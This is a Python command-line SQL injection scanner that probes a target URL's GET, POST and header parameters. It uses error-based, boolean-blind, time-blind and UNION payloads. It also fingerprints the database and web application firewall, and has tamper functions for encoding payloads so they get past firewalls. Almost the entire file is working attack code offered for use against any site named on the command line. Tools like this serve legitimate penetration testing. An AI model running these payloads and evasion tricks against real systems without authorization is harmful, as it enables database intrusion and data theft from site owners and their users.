#!/usr/bin/env python3
"""
💉 SQL Injection Scanner | SQL注入漏洞扫描器
Author: Henry
Supports: Error-based, Boolean-blind, Time-blind, UNION-based detection
"""

import requests
import re
import time
import json
import argparse
import threading
from urllib.parse import urljoin, urlparse, parse_qs, urlencode, urlunparse
from datetime import datetime
from collections import OrderedDict

try:
    from colorama import Fore, Style, init
    init(autoreset=True)
    HAS_COLOR = True
except ImportError:
    HAS_COLOR = False
    class Fore:
        RED = GREEN = YELLOW = CYAN = MAGENTA = WHITE = RESET = ''
    class Style:
        BRIGHT = RESET_ALL = ''

# ─────────────────────────────────────────────────────────────
# Payload Database
# ─────────────────────────────────────────────────────────────

DBMS_ERRORS = {
    'MySQL': [
        r"SQL syntax.*MySQL", r"Warning.*mysql_", r"MySQLSyntaxErrorException",
        r"valid MySQL result", r"check the manual that corresponds to your MySQL",
        r"MySqlClient\.", r"com\.mysql\.jdbc", r"Unclosed quotation mark.*\'",
        r"SQLSTATE\[42000\]", r"Syntax error or access violation",
    ],
    'PostgreSQL': [
        r"PostgreSQL.*ERROR", r"Warning.*\Wpg_", r"valid PostgreSQL result",
        r"Npgsql\.", r"PG::SyntaxError", r"org\.postgresql\.util\.PSQLException",
        r"ERROR:\s+syntax error at or near",
    ],
    'MSSQL': [
        r"Driver.* SQL[\-\_\ ]*Server", r"OLE DB.* SQL Server",
        r"\bSQL Server[^&lt;&quot;]+Driver", r"Warning.*mssql_",
        r"\bSQL Server[^&lt;&quot;]+[0-9a-fA-F]{8}",
        r"System\.Data\.SqlClient\.SqlException", r"Unclosed quotation mark.*\'",
        r"Microsoft SQL Native Client error",
    ],
    'Oracle': [
        r"\bORA-[0-9][0-9][0-9][0-9]", r"Oracle error", r"Oracle.*Driver",
        r"Warning.*\Woci_", r"Warning.*\Wora_", r"oracle\.jdbc\.driver",
    ],
    'SQLite': [
        r"SQLite/JDBCDriver", r"SQLite\.Exception", r"System\.Data\.SQLite\.SQLiteException",
        r"Warning.*sqlite_", r"Warning.*SQLite3::", r"\[SQLITE_ERROR\]",
        r"SQLite error",
    ],
}

BOOLEAN_TESTS = [
    ("' OR '1'='1", "' OR '1'='2", "single-quote OR"),
    ('" OR "1"="1', '" OR "1"="2', "double-quote OR"),
    ("1 OR 1=1", "1 OR 1=2", "numeric OR"),
    ("' AND '1'='1'-- ", "' AND '1'='2'-- ", "single-quote AND"),
    ("1 AND 1=1", "1 AND 1=2", "numeric AND"),
    ("' OR 1=1-- ", "' OR 1=2-- ", "comment-based OR"),
]

TIME_PAYLOADS = [
    ("' OR SLEEP({delay})-- ", "MySQL SLEEP"),
    ("'; WAITFOR DELAY '0:0:{delay}'-- ", "MSSQL WAITFOR"),
    ("' OR pg_sleep({delay})-- ", "PostgreSQL pg_sleep"),
    ("' AND (SELECT * FROM (SELECT(SLEEP({delay})))a)-- ", "MySQL subquery SLEEP"),
    ("1; WAITFOR DELAY '0:0:{delay}'-- ", "MSSQL numeric WAITFOR"),
]

UNION_SELECT_COUNTS = [1, 3, 5, 7, 9, 11, 13, 15, 20, 25, 30]

WAF_SIGNATURES = {
    'Cloudflare': ['cf-ray', 'cloudflare', '__cfduid'],
    'Akamai': ['akamai', 'x-akamai'],
    'AWS WAF': ['x-amzn-requestid', 'awswaf'],
    'ModSecurity': ['mod_security', 'modsecurity', 'NOYB'],
    'Imperva': ['X-Iinfo', 'incap_ses'],
    'F5 BIG-IP': ['BIGipServer', 'TS01'],
    'Sucuri': ['sucuri', 'X-Sucuri'],
}

TAMPER_FUNCTIONS = {
    'comment': lambda p: p.replace(' ', '/**/'),
    'case': lambda p: ''.join(c.upper() if i % 2 else c.lower() for i, c in enumerate(p)),
    'space2plus': lambda p: p.replace(' ', '+'),
    'encode': lambda p: requests.utils.quote(p),
    'double_encode': lambda p: requests.utils.quote(requests.utils.quote(p)),
    'charencode': lambda p: ''.join(f'%{ord(c):02x}' for c in p),
    'randomcase': lambda p: ''.join(c.upper() if c.isalpha() and __import__('random').random() > 0.5 else c for c in p),
}

# ─────────────────────────────────────────────────────────────
# Scanner Class
# ─────────────────────────────────────────────────────────────

class SQLiScanner:
    def __init__(self, url, method='GET', data=None, cookies=None,
                 headers=None, tamper=None, timeout=10, threads=5,
                 delay=5, verbose=False):
        self.url = url
        self.method = method.upper()
        self.data = data
        self.cookies = self._parse_cookies(cookies)
        self.headers = headers or {}
        self.tamper = [t.strip() for t in tamper.split(',')] if tamper else []
        self.timeout = timeout
        self.threads = threads
        self.delay = delay
        self.verbose = verbose
        self.vulnerabilities = []
        self.dbms = None
        self.waf = None
        self.lock = threading.Lock()
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
        })
        if self.cookies:
            self.session.cookies.update(self.cookies)
        self.session.headers.update(self.headers)

    def _parse_cookies(self, cookie_str):
        if not cookie_str:
            return {}
        cookies = {}
        for item in cookie_str.split(';'):
            if '=' in item:
                k, v = item.strip().split('=', 1)
                cookies[k] = v
        return cookies

    def _apply_tamper(self, payload):
        for t in self.tamper:
            if t in TAMPER_FUNCTIONS:
                payload = TAMPER_FUNCTIONS[t](payload)
        return payload

    def _get_params(self):
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        return {k: v[0] for k, v in params.items()}

    def _inject_param(self, param_name, payload):
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        params[param_name] = [payload]
        new_query = urlencode(params, doseq=True)
        return urlunparse(parsed._replace(query=new_query))

    def _make_request(self, url=None, data=None, delay_check=False):
        url = url or self.url
        start = time.time()
        try:
            if self.method == 'GET':
                resp = self.session.get(url, timeout=self.timeout, allow_redirects=False)
            else:
                resp = self.session.post(url, data=data or self.data, timeout=self.timeout, allow_redirects=False)
            elapsed = time.time() - start
            return resp, elapsed
        except requests.Timeout:
            elapsed = time.time() - start
            return None, elapsed
        except Exception as e:
            if self.verbose:
                self._log(f"Request error: {e}", 'RED')
            return None, 0

    def _log(self, msg, color='WHITE'):
        if HAS_COLOR:
            c = getattr(Fore, color, '')
            print(f"{c}{msg}{Style.RESET_ALL}")
        else:
            print(msg)

    def _vuln_found(self, vuln_type, param, payload, detail=""):
        with self.lock:
            entry = {
                'type': vuln_type,
                'param': param,
                'payload': payload,
                'detail': detail,
                'url': self.url,
                'timestamp': datetime.now().isoformat(),
            }
            self.vulnerabilities.append(entry)
            self._log(f"  [!] {vuln_type} FOUND in param '{param}'", 'RED')
            self._log(f"      Payload: {payload}", 'YELLOW')
            if detail:
                self._log(f"      Detail: {detail}", 'CYAN')

    # ─── WAF Detection ───────────────────────────────────────

    def detect_waf(self):
        self._log("\n[*] Detecting WAF/IPS...", 'CYAN')
        resp, _ = self._make_request()
        if not resp:
            return None

        headers_str = str(resp.headers).lower()
        body = resp.text.lower()

        for waf_name, sigs in WAF_SIGNATURES.items():
            for sig in sigs:
                if sig.lower() in headers_str or sig.lower() in body:
                    self.waf = waf_name
                    self._log(f"  [!] WAF Detected: {waf_name}", 'RED')
                    return waf_name

        # Test with malicious payload
        test_payload = "' OR 1=1-- <script>alert(1)</script>"
        test_url = self._inject_param(list(self._get_params().keys())[0] if self._get_params() else 'id', test_payload)
        resp2, _ = self._make_request(test_url)
        if resp2 and resp2.status_code in [403, 406, 419, 429, 503]:
            self.waf = "Unknown WAF"
            self._log(f"  [!] WAF Detected (status {resp2.status_code})", 'RED')
            return self.waf

        self._log("  [+] No WAF detected", 'GREEN')
        return None

    # ─── DBMS Fingerprint ────────────────────────────────────

    def fingerprint_dbms(self, param):
        self._log("\n[*] Fingerprinting DBMS...", 'CYAN')
        test_payloads = ["'", "1'", "1')", "1' AND 1=CONVERT(int,(SELECT @@version))-- "]

        for payload in test_payloads:
            tampered = self._apply_tamper(payload)
            test_url = self._inject_param(param, tampered)
            resp, _ = self._make_request(test_url)
            if not resp:
                continue

            body = resp.text
            for dbms, patterns in DBMS_ERRORS.items():
                for pattern in patterns:
                    if re.search(pattern, body, re.IGNORECASE):
                        self.dbms = dbms
                        self._log(f"  [+] DBMS: {dbms}", 'GREEN')
                        return dbms

        self._log("  [?] Could not fingerprint DBMS", 'YELLOW')
        return None

    # ─── Error-based SQLi ────────────────────────────────────

    def test_error_based(self, param):
        self._log(f"\n[*] Testing Error-based SQLi on '{param}'...", 'CYAN')

        error_payloads = [
            "'", "\"", "' OR '1'='1", "') OR ('1'='1",
            "1'", "1')", "1' ORDER BY 100--",
            "' AND 1=CONVERT(int,(SELECT @@version))-- ",
            "' AND extractvalue(1,concat(0x7e,(SELECT @@version)))-- ",
            "' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- ",
            "1 UNION SELECT NULL,NULL,NULL-- ",
        ]

        for payload in error_payloads:
            tampered = self._apply_tamper(payload)
            test_url = self._inject_param(param, tampered)
            resp, _ = self._make_request(test_url)
            if not resp:
                continue

            body = resp.text
            for dbms, patterns in DBMS_ERRORS.items():
                for pattern in patterns:
                    if re.search(pattern, body, re.IGNORECASE):
                        self._vuln_found("Error-based SQLi", param, tampered, f"DBMS: {dbms}")
                        self.dbms = dbms
                        return True
        return False

    # ─── Boolean-blind SQLi ──────────────────────────────────

    def test_boolean_blind(self, param):
        self._log(f"\n[*] Testing Boolean-blind SQLi on '{param}'...", 'CYAN')

        # Get baseline
        base_resp, _ = self._make_request()
        if not base_resp:
            return False
        base_len = len(base_resp.text)
        base_status = base_resp.status_code

        for true_payload, false_payload, desc in BOOLEAN_TESTS:
            true_tampered = self._apply_tamper(true_payload)
            false_tampered = self._apply_tamper(false_payload)

            true_url = self._inject_param(param, true_tampered)
            false_url = self._inject_param(param, false_tampered)

            true_resp, _ = self._make_request(true_url)
            false_resp, _ = self._make_request(false_url)

            if not true_resp or not false_resp:
                continue

            true_len = len(true_resp.text)
            false_len = len(false_resp.text)

            # Check for significant difference
            if (abs(true_len - base_len) < abs(false_len - base_len) and
                abs(true_len - base_len) < 50 and abs(false_len - base_len) > 100):
                self._vuln_found("Boolean-blind SQLi", param, true_payload,
                               f"True len={true_len}, False len={false_len}, Base len={base_len}")
                return True

            # Status code difference
            if (true_resp.status_code == base_status and
                false_resp.status_code != base_status):
                self._vuln_found("Boolean-blind SQLi", param, true_payload,
                               f"Status: true={true_resp.status_code}, false={false_resp.status_code}")
                return True

        return False

    # ─── Time-blind SQLi ─────────────────────────────────────

    def test_time_blind(self, param):
        self._log(f"\n[*] Testing Time-blind SQLi on '{param}'...", 'CYAN')

        # Baseline timing
        times = []
        for _ in range(3):
            _, elapsed = self._make_request()
            times.append(elapsed)
        avg_baseline = sum(times) / len(times)

        for payload_template, desc in TIME_PAYLOADS:
            payload = payload_template.format(delay=self.delay)
            tampered = self._apply_tamper(payload)
            test_url = self._inject_param(param, tampered)

            _, elapsed = self._make_request(test_url, delay_check=True)

            if elapsed >= self.delay - 1 and elapsed > avg_baseline + self.delay - 2:
                self._vuln_found("Time-blind SQLi", param, tampered,
                               f"Delay: {elapsed:.1f}s (expected {self.delay}s), baseline: {avg_baseline:.1f}s")
                return True

        return False

    # ─── UNION-based SQLi ────────────────────────────────────

    def test_union_based(self, param):
        self._log(f"\n[*] Testing UNION-based SQLi on '{param}'...", 'CYAN')

        # Get baseline length
        base_resp, _ = self._make_request()
        if not base_resp:
            return False
        base_len = len(base_resp.text)

        for count in UNION_SELECT_COUNTS:
            nulls = ','.join(['NULL'] * count)
            payload = f"' UNION SELECT {nulls}-- "
            tampered = self._apply_tamper(payload)
            test_url = self._inject_param(param, tampered)

            resp, _ = self._make_request(test_url)
            if not resp:
                continue

            if resp.status_code == 200 and abs(len(resp.text) - base_len) < 500:
                self._vuln_found("UNION-based SQLi", param, tampered,
                               f"Column count: ~{count}")
                return True

        # ORDER BY method
        for col in range(1, 20):
            payload = f"' ORDER BY {col}-- "
            tampered = self._apply_tamper(payload)
            test_url = self._inject_param(param, tampered)

            resp, _ = self._make_request(test_url)
            if not resp:
                continue

            if resp.status_code != 200 or 'error' in resp.text.lower():
                if col > 1:
                    nulls = ','.join(['NULL'] * (col - 1))
                    payload2 = f"' UNION SELECT {nulls}-- "
                    tampered2 = self._apply_tamper(payload2)
                    test_url2 = self._inject_param(param, tampered2)
                    resp2, _ = self._make_request(test_url2)
                    if resp2 and resp2.status_code == 200:
                        self._vuln_found("UNION-based SQLi", param, tampered2,
                                       f"Column count: {col - 1} (ORDER BY method)")
                        return True
                break

        return False

    # ─── Header Injection ────────────────────────────────────

    def test_header_injection(self):
        self._log("\n[*] Testing header-based injection...", 'CYAN')

        header_targets = {
            'User-Agent': "' OR '1'='1",
            'Referer': "' OR '1'='1",
            'X-Forwarded-For': "' OR '1'='1",
            'Cookie': self.cookies,
        }

        base_resp, _ = self._make_request()
        if not base_resp:
            return False

        for header_name, test_value in header_targets.items():
            if header_name == 'Cookie':
                continue
            original = self.session.headers.get(header_name, '')
            self.session.headers[header_name] = test_value
            resp, _ = self._make_request()
            self.session.headers[header_name] = original

            if resp:
                for dbms, patterns in DBMS_ERRORS.items():
                    for pattern in patterns:
                        if re.search(pattern, resp.text, re.IGNORECASE):
                            self._vuln_found("Header-based SQLi", header_name, test_value, f"DBMS: {dbms}")
                            return True
        return False

    # ─── Main Scan ───────────────────────────────────────────

    def scan(self):
        print(f"\n{'='*60}")
        print(f"💉 SQL Injection Scanner")
        print(f"{'='*60}")
        print(f"  Target  : {self.url}")
        print(f"  Method  : {self.method}")
        print(f"  Tamper  : {', '.join(self.tamper) if self.tamper else 'None'}")
        print(f"  Threads : {self.threads}")
        print(f"  Started : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print(f"{'='*60}")

        # Get parameters
        params = self._get_params()
        if not params and self.method == 'GET':
            self._log("\n[-] No GET parameters found. Use POST data or add params to URL.", 'RED')
            return

        self._log(f"\n[*] Found parameters: {', '.join(params.keys())}", 'CYAN')

        # Detect WAF
        self.detect_waf()

        # Test headers
        self.test_header_injection()

        # Test each parameter
        for param in params:
            self.fingerprint_dbms(param)
            self.test_error_based(param)
            self.test_boolean_blind(param)
            self.test_time_blind(param)
            self.test_union_based(param)

        # Also test POST params
        if self.data and self.method == 'POST':
            post_params = parse_qs(self.data, keep_blank_values=True)
            for param in post_params:
                self._log(f"\n[*] Testing POST param '{param}'...", 'CYAN')
                for true_payload, false_payload, desc in BOOLEAN_TESTS:
                    tampered = self._apply_tamper(true_payload)
                    modified_data = self.data.replace(f"{param}={post_params[param][0]}",
                                                      f"{param}={tampered}")
                    resp, _ = self._make_request(data=modified_data)
                    if resp and resp.status_code == 200:
                        base_resp, _ = self._make_request()
                        if base_resp and abs(len(resp.text) - len(base_resp.text)) > 100:
                            self._vuln_found("POST Boolean-blind", param, tampered)
                            break

        self._print_report()

    def _print_report(self):
        print(f"\n{'='*60}")
        print(f"📊 Scan Report")
        print(f"{'='*60}")

        if self.waf:
            print(f"  WAF  : {self.waf}")
        if self.dbms:
            print(f"  DBMS : {self.dbms}")

        if self.vulnerabilities:
            print(f"\n  🔴 Found {len(self.vulnerabilities)} vulnerability(ies):\n")
            for i, v in enumerate(self.vulnerabilities, 1):
                print(f"  {i}. [{v['type']}]")
                print(f"     Parameter: {v['param']}")
                print(f"     Payload  : {v['payload']}")
                if v['detail']:
                    print(f"     Detail   : {v['detail']}")
                print()
        else:
            print(f"\n  🟢 No SQL injection vulnerabilities found.")
            print(f"     (Note: This doesn't guarantee the target is secure)")

        print(f"{'='*60}\n")

    def save_report(self, filename):
        report = {
            'url': self.url,
            'method': self.method,
            'timestamp': datetime.now().isoformat(),
            'waf': self.waf,
            'dbms': self.dbms,
            'vulnerabilities': self.vulnerabilities,
        }
        with open(filename, 'w') as f:
            json.dump(report, f, indent=2)
        self._log(f"\n[+] Report saved to {filename}", 'GREEN')


def main():
    parser = argparse.ArgumentParser(
        description="💉 SQL Injection Scanner",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  %(prog)s -u "http://target.com/page?id=1"
  %(prog)s -u "http://target.com/page?id=1" --tamper comment,case
  %(prog)s -u "http://target.com/login" -m POST -d "user=admin&pass=test"
  %(prog)s -u "http://target.com/page?id=1" -v --report result.json
        """
    )
    parser.add_argument("-u", "--url", required=True, help="Target URL")
    parser.add_argument("-m", "--method", default="GET", choices=["GET", "POST"])
    parser.add_argument("-d", "--data", help="POST data (e.g., 'user=admin&pass=123')")
    parser.add_argument("-c", "--cookies", help="Cookies (e.g., 'session=abc123')")
    parser.add_argument("-H", "--header", action="append", help="Custom header (repeatable)")
    parser.add_argument("--tamper", help="Tamper scripts (comma-separated: comment,case,encode)")
    parser.add_argument("--timeout", type=int, default=10, help="Request timeout")
    parser.add_argument("--threads", type=int, default=5, help="Thread count")
    parser.add_argument("--delay", type=int, default=5, help="Time-based delay threshold")
    parser.add_argument("-v", "--verbose", action="store_true", help="Verbose output")
    parser.add_argument("--report", help="Save JSON report to file")

    args = parser.parse_args()

    headers = {}
    if args.header:
        for h in args.header:
            k, v = h.split(':', 1)
            headers[k.strip()] = v.strip()

    scanner = SQLiScanner(
        url=args.url,
        method=args.method,
        data=args.data,
        cookies=args.cookies,
        headers=headers,
        tamper=args.tamper,
        timeout=args.timeout,
        threads=args.threads,
        delay=args.delay,
        verbose=args.verbose,
    )

    scanner.scan()

    if args.report:
        scanner.save_report(args.report)


if __name__ == "__main__":
    main()
